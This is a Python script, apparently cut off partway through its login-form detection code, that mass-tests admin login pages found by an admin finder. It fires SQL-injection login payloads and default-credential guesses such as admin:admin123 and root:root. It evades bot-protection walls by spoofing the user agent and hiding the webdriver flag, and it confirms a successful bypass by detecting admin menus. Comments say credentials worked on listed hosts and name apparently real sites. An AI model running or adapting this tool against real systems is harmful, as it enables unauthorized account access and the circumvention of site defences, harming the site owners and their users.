#!/usr/bin/env python3
"""
auth_bypass.py v3 — login bypass tester yang HANYA melaporkan temuan terbukti.

Aturan inti:
  - result.txt hanya berisi URL yang benar-benar bisa login.
  - Satu temuan ditulis hanya kalau lolos DUA bukti sekaligus:
      1. verify  : path terlindungi terbuka tanpa form login DAN punya bukti
                    positif (menu/logout/nav admin). Halaman 404/500 tidak dihitung.
      2. reproduce: cookie+storage dibersihkan, payload diulang, berhasil lagi.
  - Status "SUSPECT" DIHAPUS. Yang tidak lolos dua bukti = NO_BYPASS (tidak ditulis).

Bentuk form dideteksi lebih dulu; payload dipilih per bentuk. Bagian yang bukan
form login (newsletter, registrasi, OTP-only, gate passkey) tidak diuji.

Usage:
  python auth_bypass.py -l results_admin_finder.txt --dry-run
  python auth_bypass.py -l results_admin_finder.txt -t 4 --delay 2.5
  python auth_bypass.py -u https://host/admin/login.php --show
"""
from __future__ import annotations

import argparse
import json
import math
import os
import queue
import random
import re
import subprocess
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime
from urllib.parse import urlparse

try:
    import requests
    import urllib3
    from bs4 import BeautifulSoup
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    HAVE_HTTP = True
except Exception:
    HAVE_HTTP = False

try:
    from termcolor import colored
except Exception:
    def colored(s, *_a, **_k):
        return s

PRINT_LOCK = threading.Lock()
RESULT_LOCK = threading.Lock()
STOP = threading.Event()          # Ctrl+C -> worker berhenti di batas target
PROGRESS = {"done": 0, "hits": 0}
VERBOSE = False                   # progress + baris HIT di terminal (--verbose)

RUN_DIR = "."
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# ------------------------------------------------------------------ BOT WALL
# Interstitial JS challenge (LiteSpeed/openresty "One moment, please...",
# wsidchk / wssplashchk). Plain HTTP always answers the wall, a real browser
# clears it in ~6s. Pre-screen MUST NOT treat the wall as "no form" or 3 of 7
# targets get dropped before the browser ever runs.
WALL_TITLE_RE = re.compile(r"(one moment|just a moment|checking your browser|"
                           r"verify you are human|attention required)", re.I)
WALL_BODY_RE = re.compile(r"(wsidchk|wssplashchk|cf-browser-verification|"
                          r"window\.location\.reload|ddos protection|"
                          r"please enable javascript and cookies)", re.I)
WALL_WAIT = 30                     # wall clears in ~6s; 30s is the hard ceiling
WALL_POLL = 0.5

MIN_DELAY, MAX_DELAY = 1.2, 2.8
PAGE_TIMEOUT = 22
SUBMIT_WAIT = 7.0
PRESCREEN_TIMEOUT = 10
PRESCREEN_WORKERS = 20
MAX_ATTEMPTS = 10
BACKOFF_DELAYS = [5, 15, 45]
BLOCK_MAX_RETRIES = 2
CRED_GUESS_MAX = 6
PASSKEY_TEST = False


def log(msg, color=None, end="\n"):
    with PRINT_LOCK:
        if color:
            print(colored(msg, color), end=end, flush=True)
        else:
            print(msg, end=end, flush=True)


def pause():
    time.sleep(random.uniform(MIN_DELAY, max(MIN_DELAY, MAX_DELAY)))


# ============================================================ SHAPE DETECTION
TEL_RE = re.compile(r"(phone|mobile|tel\b|tel_|handphone|whatsapp|msisdn|nomor|telepon|no_hp|hp\b)", re.I)
EMAIL_RE = re.compile(r"(email|mail)", re.I)
OTP_RE = re.compile(r"(otp|otc|^code$|_code$|passkey|^pin$|kode|2fa|mfa|totp)", re.I)
CSRF_RE = re.compile(r"(csrf|token|nonce|authenticity)", re.I)
CAPTCHA_RE = re.compile(r"captcha|g-recaptcha|h-captcha|turnstile", re.I)
SIGNUP_RE = re.compile(r"(register|signup|sign-up|daftar|subscribe|newsletter|contact|lead)", re.I)
IDENTITY_NAMES = re.compile(r"(user|login|uname|account|identity|uid|staff|admin|email|mail|tel|phone|mobile|hp)", re.I)
PASSFIELD_RE = re.compile(r"(passkey|admin_pass|login_pass|pin|kode|unlock)", re.I)


def classify_shape(meta_fields):
    """meta_fields: list dict(name,id,type,placeholder). Satu form / satu container."""
    vis = [f for f in meta_fields
           if f["type"] not in ("hidden", "submit", "button", "image", "checkbox",
                                "radio", "file", "reset", "range", "color", "date")]
    if not vis:
        return "no_field"

    pw = [f for f in vis if f["type"] == "password"]
    tel = [f for f in vis if f["type"] == "tel" or
           (TEL_RE.search(f"{f['name']} {f['id']} {f['placeholder']}") and not CSRF_RE.search(f["name"]))]
    email = [f for f in vis if f["type"] == "email" or EMAIL_RE.search(f"{f['name']} {f['id']}")]
    otp = [f for f in vis if OTP_RE.search(f"{f['name']} {f['id']}")]
    text = [f for f in vis if f["type"] in ("text", "username", "search", "number")]
    other = [f for f in vis if f["type"] not in ("text", "username", "search", "number",
                                                 "password", "email", "tel")]

    if SIGNUP_RE.search(" ".join(f"{f['name']} {f['id']}" for f in vis)):
        return "not_login"
    if len(pw) > 1:
        return "not_login"
    if len(vis) > 5 and len(pw) != 1:
        return "not_login"

    if pw:
        if tel and not email:
            return "phone_pass"
        if email:
            return "email_pass"
        if text and IDENTITY_NAMES.search(
                f"{text[0]['name']} {text[0]['id']} {text[0]['placeholder']}"):
            return "user_pass"
        if text and not other:
            return "user_pass"
        nm = f"{pw[0]['name']} {pw[0]['id']}".lower()
        if PASSFIELD_RE.search(nm):
            return "passkey_only"
        if re.search(r"(pass|pwd|pw)", nm):
            return "password_only"
        return "passkey_only"

    if tel and not pw:
        return "phone_only"
    if otp and not pw:
        return "otp_only"
    if len(text) == 1 and IDENTITY_NAMES.search(f"{text[0]['name']} {text[0]['id']}"):
        return "user_only"
    if other and not text:
        return "not_login"
    return "unknown"


# ============================================================ PAYLOADS
IDENTITY_PAYLOADS = [
    ("admin'-- -", "x"),
    ("admin'#", "x"),
    ("admin'/*", "x"),
    ("' or ''='", "' or ''='"),
    ("' OR '1'='1' -- -", "x"),
    ("') OR ('1'='1", "') OR ('1'='1"),
    ('" OR "1"="1', '" OR "1"="1'),
    ("\\' OR 1=1 -- -", "x"),
    ("' OR 1=1#", "' OR 1=1#"),
    ("' OR 1=1 LIMIT 1 -- -+", "' OR 1=1 LIMIT 1 -- -+"),
]

SINGLE_PAYLOADS = [
    "admin'-- -",
    "'='",
    "' or ''='",
    "' OR '1'='1' -- -",
    "' OR 1=1#",
    "' OR 1=1 LIMIT 1 -- -+",
]

PASSKEY_VALUES = ["admin", "123456", "password", "passkey", "admin123", "unlock"]


def payloads_for(shape, budget):
    """Return list of (identity_payload|None, password_payload)."""
    if shape in ("user_pass", "email_pass", "phone_pass"):
        out = list(IDENTITY_PAYLOADS)
    elif shape in ("password_only", "passkey_only"):
        out = [(None, p) for p in SINGLE_PAYLOADS]
        if shape == "passkey_only" and PASSKEY_TEST:
            out += [(None, v) for v in PASSKEY_VALUES]
    else:
        out = []
    return out[: max(1, budget)]


def credential_guesses(shape, budget=CRED_GUESS_MAX):
    """Urutan penting: dua yang paling sering benar di lapangan ditaruh depan.

    admin:admin123 dan admin:123456 adalah dua credential yang terbukti bekerja
    pada host di list.txt; menaruhnya di belakang berarti budget habis sebelum
    sampai ke sana.
    """
    if shape == "email_pass":
        pairs = [("admin@example.com", "admin"), ("admin@admin.com", "admin"),
                 ("admin@gmail.com", "admin"), ("admin@example.com", "123456")]
    elif shape == "phone_pass":
        pairs = [("+628123456789", "admin"), ("08123456789", "123456")]
    elif shape in ("passkey_only", "password_only"):
        pairs = [(None, v) for v in PASSKEY_VALUES]
    else:
        pairs = [("admin", "admin123"), ("admin", "123456"), ("admin", "admin"),
                 ("admin", "password"), ("admin", "12345678"), ("admin", ""),
                 ("administrator", "admin"), ("root", "root")]
    return pairs[: max(1, budget)]


# ============================================================ HTTP PRE-SCREEN
def _meta_from_soup(node):
    meta = []
    for i in node.find_all(["input", "select", "textarea"]):
        typ = (i.get("type") or ("select" if i.name == "select" else "text")).lower()
        meta.append({
            "name": (i.get("name") or "").strip()[:60],
            "id": (i.get("id") or "").strip()[:60],
            "type": typ,
            "placeholder": (i.get("placeholder") or "").strip()[:60],
        })
    return meta


SCORE = {"user_pass": 5, "email_pass": 5, "phone_pass": 5, "password_only": 4,
         "passkey_only": 4, "phone_only": 3, "otp_only": 2, "user_only": 2,
         "unknown": 1, "not_login": -5, "no_field": -3}


def is_wall(title, html):
    """Halaman ini interstitial JS challenge, bukan halaman aplikasi.

    Wall menjawab SEMUA path dengan body ~12 KB yang sama, jadi status 200 dan
    ukuran body tidak berarti apa pun sampai browser menyelesaikannya.
    """
    if WALL_TITLE_RE.search(title or ""):
        return True
    return bool(WALL_BODY_RE.search((html or "")[:20000]))


def prescreen(url, timeout=PRESCREEN_TIMEOUT):
    """GET sekali. Klasifikasi bentuk form + status. Tidak mengirim kredensial."""
    rec = {"url": url, "status": 0, "size": 0, "shape": "prescreen_off",
           "captcha": "", "csrf": [], "title": "", "server": "", "error": "",
           "js_hint": False, "wall": False, "final_url": url, "waf": ""}
    if not HAVE_HTTP:
        rec["error"] = "requests/bs4 tidak tersedia"
        return rec

    s = requests.Session()
    s.headers.update({"User-Agent": UA, "Accept-Language": "en-US,en;q=0.9,id;q=0.8"})
    try:
        r = s.get(url, timeout=timeout, verify=False, allow_redirects=True)
        rec["status"] = r.status_code
        rec["final_url"] = r.url
        rec["size"] = len(r.content or b"")
        rec["server"] = (r.headers.get("server") or "")[:40]
        hdr = {k.lower(): (v or "").lower() for k, v in r.headers.items()}
        sc = hdr.get("set-cookie", "")
        if "cf-ray" in hdr or "cloudflare" in hdr.get("server", ""):
            rec["waf"] = "cloudflare"
        elif "x-sucuri-id" in hdr:
            rec["waf"] = "sucuri"
        elif "x-iinfo" in hdr or "incap_ses" in sc or "visid_incap" in sc:
            rec["waf"] = "imperva/incapsula"
        elif "akamai" in hdr.get("server", "") or "x-akamai" in hdr:
            rec["waf"] = "akamai"
        html = r.text or ""
        low = html.lower()

        soup = BeautifulSoup(html, "html.parser")
        rec["title"] = re.sub(r"\s+", " ", soup.title.get_text(strip=True) if soup.title else "")[:90]

        # ---- BOT WALL: shape dari page ini tidak bermakna, browser yang tentukan
        if is_wall(rec["title"], html):
            rec["wall"] = True
            rec["shape"] = "wall"
            return rec

        if "g-recaptcha" in low or "recaptcha.net" in low:
            rec["captcha"] = "recaptcha"
        elif "h-captcha" in low:
            rec["captcha"] = "hcaptcha"
        elif "turnstile" in low or "challenges.cloudflare.com" in low:
            rec["captcha"] = "turnstile"
        elif re.search(r'src=["\'][^"\']*captcha[^"\']*["\']', low):
            rec["captcha"] = "image"

        best_score = -99
        for f in soup.find_all("form"):
            meta = _meta_from_soup(f)
            sh = classify_shape(meta)
            sc = SCORE.get(sh, 0)
            if sc > best_score:
                best_score = sc
                rec["shape"] = sh
                rec["csrf"] = [m["name"] or m["id"] for m in meta
                               if m["type"] == "hidden" and CSRF_RE.search(m["name"] + m["id"])]

        # halaman tanpa <form> tapi tetap punya field login (panel custom rusak)
        if best_score <= -99:
            page_meta = _meta_from_soup(soup)
            sh = classify_shape(page_meta)
            if sh not in ("no_field", "unknown", "not_login", "no_form"):
                rec["shape"] = sh
                rec["csrf"] = [m["name"] or m["id"] for m in page_meta
                               if m["type"] == "hidden" and CSRF_RE.search(m["name"] + m["id"])]
            else:
                rec["shape"] = "no_form"

        # panel admin tanpa login sama sekali (banyak form aksi)
        if rec["shape"] in ("no_form", "unknown") and rec["size"] > 2000:
            acts = " ".join(((f.get("action") or "") + " " + (f.get("id") or ""))
                            for f in soup.find_all("form")).lower()
            if len(soup.find_all("form")) >= 3 and re.search(
                    r"(delete|hapus|toggle|save|simpan|edit|update)", acts):
                rec["shape"] = "open_panel"

        if rec["shape"] in ("no_form", "no_field"):
            rec["js_hint"] = bool(re.search(r'id=["\'](app|root|__next|vue|login-form)["\']', low))
        return rec
    except Exception as e:
        rec["error"] = f"{type(e).__name__}:{str(e)[:50]}"
        return rec


def prescreen_verdict(rec):
    """'probe' atau status akhir + alasan."""
    if rec["error"]:
        if "SSL" in rec["error"] or "ConnectionError" in rec["error"]:
            return "DEAD", rec["error"][:60]
        return "ERROR", rec["error"][:60]
    st = rec["status"]
    if st in (403, 429, 503):
        return "BLOCKED", f"HTTP {st}"
    if st and st >= 500:
        return "DEAD", f"HTTP {st}"
    if st in (404, 410):
        return "DEAD", f"HTTP {st}"
    if rec.get("size", 0) < 300 and rec.get("shape") not in ("user_pass", "email_pass"):
        return "DEAD", f"halaman kosong ({rec.get('size', 0)} B)"
    sh = rec["shape"]
    if sh == "wall" or rec.get("wall"):
        return "probe", "JS bot-wall (browser menyelesaikan)"
    if sh == "open_panel":
        return "OPEN_PANEL", "panel tanpa form login"
    if sh in ("no_form", "no_field", "not_login", "unknown"):
        if rec["js_hint"]:
            return "probe", f"shape={sh} (SPA, cek di browser)"
        return "NO_FORM", f"shape={sh}"
    if sh in ("otp_only", "user_only"):
        return "NO_FORM", f"shape={sh}"
    if sh == "passkey_only" and not PASSKEY_TEST:
        return "PASSKEY_GATE", "gate passkey (pakai --passkey untuk uji)"
    if sh == "password_only":
        return "probe", "shape=password_only"
    return "probe", f"shape={sh}"


# ============================================================ BROWSER LAYER
def get_screen_size():
    try:
        import tkinter
        root = tkinter.Tk()
        root.withdraw()
        w, h = root.winfo_screenwidth(), root.winfo_screenheight()
        root.destroy()
        return w, h
    except Exception:
        return 1920, 1080


def grid_geometry(idx, total, screen_w, screen_h, taskbar=60, chrome_ui=90, min_w=480, min_h=360):
    if total <= 1:
        return 0, 0, screen_w, screen_h - taskbar - chrome_ui
    best = None
    for cols in range(1, total + 1):
        rows = math.ceil(total / cols)
        cw, ch = screen_w // cols, (screen_h - taskbar) // rows
        score = min(cw / min_w, ch / min_h)
        if best is None or score > best[0]:
            best = (score, cols, rows, cw, ch)
    _, cols, rows, cw, ch = best
    return (idx % cols) * cw, (idx // cols) * ch, cw, max(240, ch - chrome_ui)


def install_requirements():
    need = []
    for mod, pkg in (("selenium", "selenium"), ("webdriver_manager", "webdriver-manager"),
                     ("termcolor", "termcolor"), ("requests", "requests"),
                     ("bs4", "beautifulsoup4")):
        try:
            __import__(mod)
        except ImportError:
            need.append(pkg)
    if not need:
        return True
    log(f"   installing: {' '.join(need)}", "yellow")
    import subprocess
    try:
        subprocess.check_call([sys.executable, "-m", "pip", "install", *need, "--quiet"],
                              stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        return True
    except Exception:
        log(f"   pip gagal, jalankan manual: pip install {' '.join(need)}", "red")
        return False


def resolve_driver():
    """Selenium Manager bisa menemukan Chrome+driver sendiri.
    Kalau tidak, pakai webdriver-manager sebagai cadangan."""
    try:
        from webdriver_manager.chrome import ChromeDriverManager
        from webdriver_manager.core.os_manager import ChromeType
        return ChromeDriverManager(chrome_type=ChromeType.GOOGLE).install()
    except Exception as e:
        log(f"   driver auto-download gagal: {str(e)[:60]}", "yellow")
        return None


MEDIA_PATTERNS = ["*.woff", "*.woff2", "*.ttf", "*.otf", "*.mp4", "*.webm", "*.mp3",
                  "*.png", "*.jpg", "*.jpeg", "*.gif", "*.webp", "*.avif"]


def set_media_block(d, enabled):
    try:
        d.execute_cdp_cmd("Network.enable", {})
        d.execute_cdp_cmd("Network.setBlockedURLs", {"urls": MEDIA_PATTERNS if enabled else []})
    except Exception:
        pass


def silence_child_stderr():
    """Bungkam stderr proses ini dan semua anaknya (Chrome/chromedriver).

    Chrome di Windows menempel ke konsol induk (AttachConsole), jadi menutup fd
    Python saja tidak cukup: handle Win32 STD_ERROR_HANDLE juga harus diarahkan
    ke NUL. Di POSIX, dup2 fd 2 sudah memadai.

    Pesan tool ditulis ke stdout, jadi tidak terpengaruh. Exception ditangkap di
    __main__ dan dicetak ke stdout."""
    try:
        fd = os.open(os.devnull, os.O_WRONLY)
        os.dup2(fd, 2)
    except Exception:
        pass

    if os.name == "nt":
        try:
            import ctypes
            from ctypes import wintypes
            k32 = ctypes.windll.kernel32
            GENERIC_WRITE, FILE_SHARE_RW, OPEN_EXISTING = 0x40000000, 0x3, 3
            h = k32.CreateFileW("NUL", GENERIC_WRITE, FILE_SHARE_RW, None,
                                OPEN_EXISTING, 0, None)
            if h and h != wintypes.HANDLE(-1).value:
                k32.SetStdHandle(-12, h)          # STD_ERROR_HANDLE
        except Exception:
            pass


def _chrome_service(driver_path=None):
    """chromedriver service dengan output konsol dibungkam."""
    from selenium.webdriver.chrome.service import Service as ChromeService
    for kwargs in ({"log_path": os.devnull, "log_output": subprocess.DEVNULL,
                    "service_args": ["--silent"]},
                   {"log_path": os.devnull, "service_args": ["--silent"]},
                   {"service_args": ["--silent"]},
                   {}):
        try:
            return ChromeService(driver_path, **kwargs) if driver_path else ChromeService(**kwargs)
        except TypeError:
            continue
    return ChromeService(driver_path)


def create_driver(show=False, insecure=False, driver_path=None,
                  slot=(0, 1), screen=(1920, 1080), binary=None):
    from selenium import webdriver
    from selenium.webdriver.chrome.service import Service as ChromeService
    from selenium.webdriver.chrome.options import Options as ChromeOptions

    o = ChromeOptions()
    o.page_load_strategy = "eager"
    if binary:
        o.binary_location = binary
    o.add_experimental_option("excludeSwitches", ["enable-logging", "enable-automation"])
    o.add_experimental_option("useAutomationExtension", False)
    # UA WAJIB di-override: headless Chrome asli melaporkan "HeadlessChrome/…",
    # dan bot-wall LiteSpeed memeriksa /headless|bytespider/i.test(navigator.userAgent)
    # lalu mencatat failedChecks -> wall tidak pernah lewat. Override ini satu-satunya
    # yang membuat challenge selesai di 3 host dari 7 di list.txt.
    o.add_argument(f"--user-agent={UA}")
    for a in ("--log-level=3", "--silent", "--disable-logging", "--disable-dev-shm-usage",
              "--no-sandbox", "--disable-gpu", "--disable-extensions",
              "--disable-blink-features=AutomationControlled",
              "--disable-background-timer-throttling",
              "--disable-backgrounding-occluded-windows",
              "--disable-renderer-backgrounding",
              "--disable-features=TranslateUI,OptimizationGuideModelDownloading,"
              "OptimizationHints,OptimizationGuideOnDeviceModel",
              "--disable-ipc-flooding-protection"):
        o.add_argument(a)
    if insecure:
        o.add_argument("--ignore-certificate-errors")
        o.add_argument("--allow-running-insecure-content")
        o.add_argument("--disable-web-security")
    if not show:
        o.add_argument("--headless=new")
        o.add_argument("--window-size=1400,900")

    wid, total = slot
    if show:
        gx, gy, gw, gh = grid_geometry(wid, total, screen[0], screen[1])
        o.add_argument(f"--window-position={gx},{gy}")
        o.add_argument(f"--window-size={gw},{gh}")

    try:
        d = webdriver.Chrome(service=_chrome_service(driver_path), options=o)
    except Exception:
        d = webdriver.Chrome(options=o)          # Selenium Manager ambil alih
    d.set_page_load_timeout(PAGE_TIMEOUT)
    # navigator.webdriver === true adalah check pertama di bot-wall (webdriverCheck).
    # HANYA properti ini yang di-patch: bot-wall juga membandingkan
    # PluginArray.prototype === navigator.plugins.__proto__, jadi mengganti
    # plugins dengan array biasa justru MEMBUAT check gagal (pluginArraySpoofing)
    # dan wall tidak pernah lewat.
    try:
        d.execute_cdp_cmd("Page.addScriptToEvaluateOnNewDocument", {"source":
            "Object.defineProperty(navigator,'webdriver',{get:()=>undefined});"})
    except Exception:
        pass
    set_media_block(d, True)
    return d


def reset_browser(d):
    for cmd in ("Network.clearBrowserCookies", "Network.clearBrowserCache"):
        try:
            d.execute_cdp_cmd(cmd, {})
        except Exception:
            pass
    try:
        d.delete_all_cookies()
    except Exception:
        pass
    try:
        d.execute_script("try{localStorage.clear();sessionStorage.clear()}catch(e){}")
    except Exception:
        pass

def reset_browser_light(d):
    """Hapus cookie + storage saja, tanpa clear cache. Kurangi session churn."""
    try:
        d.delete_all_cookies()
    except Exception:
        pass
    try:
        d.execute_script("try{localStorage.clear();sessionStorage.clear()}catch(e){}")
    except Exception:
        pass


# ------------------------------------------------------------- DOM helpers
JS_ALERT = """
try{
  var s=['.alert','.alert-danger','.alert-error','.error','.errors','.error-message',
         '.message','.msg','.flash','.notification','.toast','.invalid-feedback',
         '#error','#err','.form-error','.login-error','.text-danger'];
  for(var i=0;i<s.length;i++){
    var e=document.querySelector(s[i]);
    if(e && e.offsetParent!==null){var t=(e.innerText||'').trim(); if(t) return t.slice(0,200);}
  }
}catch(e){}
return '';
"""

JS_PW_VISIBLE = """
try{
  var a=document.querySelectorAll('input[type=password]');
  for(var i=0;i<a.length;i++){var e=a[i];
    if(e.offsetParent!==null && e.getBoundingClientRect().width>0 && !e.disabled) return 1;}
}catch(e){}
return 0;
"""

JS_BODY_LEN = "return document.body ? (document.body.innerText||'').length : 0;"

# Satu panggilan untuk seluruh status halaman: wall / password / marker sesi / nav.
JS_STATE = """
try{
  var t = document.title || '';
  var body = document.body ? (document.body.innerText||'') : '';
  var wall = /one moment|just a moment|checking your browser|verify you are human/i.test(t)
             || /wsidchk|wssplashchk/.test(document.documentElement.innerHTML.slice(0,20000));
  var pws = document.querySelectorAll('input[type=password]');
  var n = 0;
  for (var i=0;i<pws.length;i++){ if(pws[i].offsetParent!==null && pws[i].getBoundingClientRect().width>0 && !pws[i].disabled) n++; }
  var words=['logout','log out','sign out','signout','keluar','dashboard','pengaturan',
             'settings','pengguna','users','pesanan','orders','laporan','reports',
             'manage','management','admin'];
  var hits=[];
  var as=document.querySelectorAll('a,button,[role=menuitem]');
  for (var j=0;j<as.length;j++){
    var tx=(as[j].innerText||'').toLowerCase().trim();
    var hh=(as[j].getAttribute('href')||'').toLowerCase();
    for (var k=0;k<words.length;k++){
      if(tx.indexOf(words[k])!==-1||hh.indexOf(words[k])!==-1){ if(hits.indexOf(words[k])===-1) hits.push(words[k]); break; }
    }
  }
  return {title:t, url:location.href, wall:wall, pw:n,
          nav:document.querySelectorAll('nav a,aside a,.sidebar a,#sidebar a,.menu a,.navbar a').length,
          hits:hits.slice(0,8), blen:body.length,
          head:body.slice(0,160).replace(/\\s+/g,' ')};
}catch(e){ return {title:'',url:'',wall:false,pw:0,nav:0,hits:[],blen:0,head:'',err:String(e)}; }
"""


def page_state(d):
    """Snapshot status halaman dalam satu round-trip."""
    for _ in range(3):
        try:
            return d.execute_script(JS_STATE)
        except Exception:
            time.sleep(0.3)
    return {"title": "", "url": "", "wall": False, "pw": 0, "nav": 0,
            "hits": [], "blen": 0, "head": ""}


def clear_wall(d, limit=WALL_WAIT):
    """Tunggu interstitial selesai, lalu kembalikan state final.

    Challenge LiteSpeed me-reload sendiri tiap 5s dan butuh ~6s untuk lolos.
    Tanpa wait ini, halaman wall dibaca sebagai 'no form' dan target dibuang.
    """
    t0 = time.time()
    st = page_state(d)
    while time.time() - t0 < limit:
        if not st.get("wall"):
            if st.get("pw") or (time.time() - t0) > 8:
                return st
        time.sleep(WALL_POLL)
        st = page_state(d)
    return st

JS_LOGOUT = """
try{
  var w=['logout','log out','sign out','signout','keluar','çıkış','退出','登出','خروج'];
  var a=document.querySelectorAll('a,button,[role=menuitem]');
  for(var i=0;i<a.length;i++){
    var t=(a[i].innerText||'').toLowerCase().trim();
    var h=(a[i].getAttribute('href')||'').toLowerCase();
    for(var j=0;j<w.length;j++){ if(t.indexOf(w[j])!==-1||h.indexOf(w[j])!==-1) return 1; }
  }
}catch(e){}
return 0;
"""

# nav/menu admin: bukti positif bahwa halaman adalah area terautentikasi
# FIX #2: `nav.length>=4` dibuang. Homepage publik (estatechecks nav=8,
# refugioaurora nav=12, 404 bertemplate nav=30-637) memenuhi syarat itu.
# Sekarang butuh minimal 2 link nav yang benar-benar bernama menu admin.
JS_ADMIN_NAV = """
try{
  var nav=document.querySelectorAll('nav a,aside a,.sidebar a,#sidebar a,.menu a,.navbar a,header a');
  var w=['dashboard','pengaturan','settings','pengguna','users','pesanan','orders',
         'produk','products','laporan','reports','profil','profile'];
  var n=0;
  for(var i=0;i<nav.length;i++){
    var t=(nav[i].innerText||'').toLowerCase().trim();
    for(var j=0;j<w.length;j++){ if(t.indexOf(w[j])!==-1){ n++; break; } }
  }
  return n>=2 ? 1 : 0;
}catch(e){}
return 0;
"""

BLOCK_MARKERS = ["just a moment", "checking your browser", "verify you are human",
                 "cf-browser-verification", "attention required", "too many requests",
                 "unusual traffic", "ddos protection", "request blocked",
                 "enable javascript and cookies to continue"]

ERROR_PAGE_RE = re.compile(
    r"(404|not\s*found|tidak\s*ditemukan|500|internal\s*server\s*error|"
    r"403\s*forbidden|access\s*denied|unauthorized|page\s*not\s*found|"
    # FIX #3: 404 lokal yang selama ini lolos sebagai "area terautentikasi"
    r"nicht\s*gefunden|niet\s*gevonden|niet\s*gevonden|page\s*non\s*trouv|"
    r"страниц[а-я]*\s*не\s*найден|сторінк[а-я]*\s*не\s*знайден|не\s*знайдено|"
    r"знайдено|pagina\s*non\s*trovat|non\s*pu[òo]\s*essere\s*trovat|"
    r"no\s*encontrad|p[áa]gina\s*no\s*encontrada|nie\s*znaleziono|"
    r"bulunamad|ページが見つかりません|見つかりません|찾을\s*수\s*없|"
    r"n[ãa]o\s*encontrad|not\s*be\s*found)", re.I)


def nav_status(d):
    """Status HTTP dokumen saat ini, dari performance entry (tanpa request baru)."""
    try:
        raw = d.execute_script(
            "try{const n=performance.getEntriesByType('navigation')[0];"
            "return n&&n.responseStatus?n.responseStatus:0}catch(e){return 0}")
        return int(raw or 0)
    except Exception:
        return 0


def visible_password(d):
    try:
        return bool(d.execute_script(JS_PW_VISIBLE))
    except Exception:
        return False


def alert_text(d):
    try:
        return (d.execute_script(JS_ALERT) or "").strip()
    except Exception:
        return ""


def body_len(d):
    try:
        return int(d.execute_script(JS_BODY_LEN) or 0)
    except Exception:
        return 0


def has_logout(d):
    try:
        return bool(d.execute_script(JS_LOGOUT))
    except Exception:
        return False


def has_admin_nav(d):
    try:
        return bool(d.execute_script(JS_ADMIN_NAV))
    except Exception:
        return False


def error_page_text(text):
    """Pure helper: teks yang jelas halaman error, bukan area admin.

    FIX #3: batas 400 karakter dibuang. 404 lokal (nodelijk 30 link,
    formosishop 637 link) sering panjang dan ber-template, jadi dulu lolos.
    """
    if not text:
        return False
    return bool(ERROR_PAGE_RE.search(text.strip()))


def is_error_page(d):
    """404/500/forbidden bukan bukti area terautentikasi."""
    # FIX #3a: status HTTP nyata dari performance entry, bukan hanya teks
    if nav_status(d) in (404, 410, 500, 502, 503):
        return True
    try:
        title = (d.title or "").lower()
    except Exception:
        title = ""
    if title and ERROR_PAGE_RE.search(title):
        return True
    try:
        head = (d.execute_script(
            "return (document.body?document.body.innerText:'').slice(0,600).toLowerCase();") or "")
    except Exception:
        head = ""
    return error_page_text(head)


def path_of(u):
    return urlparse(u).path.rstrip("/") or "/"


def fingerprint(d):
    return {
        "path": path_of(d.current_url),
        "pw": visible_password(d),
        "title": (d.title or "")[:80],
        "len_bucket": body_len(d) // 200,
        "alert": alert_text(d)[:80],
    }


def fp_equal(a, b):
    # alert sengaja diabaikan: pesan error berbeda tetap harus dibaca sebagai gagal
    return (a["path"] == b["path"] and a["pw"] == b["pw"] and
            a["title"] == b["title"] and a["len_bucket"] == b["len_bucket"])


def detect_blocked(d):
    try:
        raw = d.execute_script(
            "try{const n=performance.getEntriesByType('navigation')[0];"
            "return n&&n.responseStatus?n.responseStatus:0}catch(e){return 0}")
        if int(raw or 0) in (403, 429, 503):
            return f"HTTP {raw}"
    except Exception:
        pass
    try:
        src = (d.page_source or "")[:60000].lower()
        for m in BLOCK_MARKERS:
            if m in src:
                return f"marker: {m}"
    except Exception:
        pass
    return None


def ready_state(d):
    try:
        return d.execute_script("return document.readyState") or ""
    except Exception:
        return ""


def settle(d, timeout=4.0):
    """Tunggu dokumen selesai DAN ukuran body stabil. Tanpa ini klasifikasi bisa
    menilai halaman transisi (body kosong) dan membacanya sebagai login sukses."""
    t0 = time.time()
    last, stable = -1, 0
    while time.time() - t0 < timeout:
        rs, ln = ready_state(d), body_len(d)
        if rs in ("interactive", "complete") and ln > 0:
            if ln == last:
                stable += 1
                if stable >= 2:
                    return True
            else:
                stable, last = 0, ln
        time.sleep(0.12)
    return False


def goto(d, url, timeout=None):
    from selenium.common.exceptions import TimeoutException, WebDriverException
    try:
        d.set_page_load_timeout(timeout or PAGE_TIMEOUT)
        d.get(url)
    except TimeoutException:
        try:
            d.execute_script("window.stop();")
        except Exception:
            return True
    except WebDriverException:
        return False
    clear_wall(d)                     # wall LiteSpeed: tunggu challenge selesai
    settle(d, 3.5)
    return True


def visible_css(d, css):
    from selenium.webdriver.common.by import By
    out = []
    try:
        for el in d.find_elements(By.CSS_SELECTOR, css):
            try:
                if el.is_displayed() and el.is_enabled():
                    out.append(el)
            except Exception:
                continue
    except Exception:
        pass
    return out


def find_login_form(d):
    """Field di-scope ke form/container yang memuat input password.
    Menangani: form normal, form dengan password type=text, dan halaman tanpa <form>."""
    from selenium.webdriver.common.by import By

    pws = visible_css(d, "input[type='password']")
    if not pws:
        pws = [el for el in visible_css(
            d, "input[name*='pass'],input[id*='pass'],input[name*='pwd'],input[id*='pwd'],"
               "input[name*='pw'],input[id*='pw']")
            if (el.get_attribute("type") or "text").lower() in ("text", "password")]
    if not pws:
        return None

    for pw in pws:
        form = None
        try:
            form = pw.find_element(By.XPATH, "./ancestor::form[1]")
        except Exception:
            form = None

        if form is not None:
            try:
                inputs = form.find_elements(By.CSS_SELECTOR, "input,select,textarea")
            except Exception:
                inputs = [pw]
        else:
            inputs = []
            try:
                parent = pw.find_element(By.XPATH, "./parent::*")
                inputs = parent.find_elements(By.CSS_SELECTOR, "input,select,textarea")
            except Exception:
                pass
            if len(inputs) < 2:
                inputs = [pw]

        meta, id_el, pw_el = [], None, pw
        for i in inputs:
            try:
                typ = (i.get_attribute("type") or "text").lower()
                name = (i.get_attribute("name") or "").strip()
                iid = (i.get_attribute("id") or "").strip()
                ph = (i.get_attribute("placeholder") or "").strip()
                if not i.is_displayed():
                    continue
                meta.append({"name": name, "id": iid, "type": typ, "placeholder": ph})
                if typ in ("text", "email", "tel", "username", "number") and id_el is None:
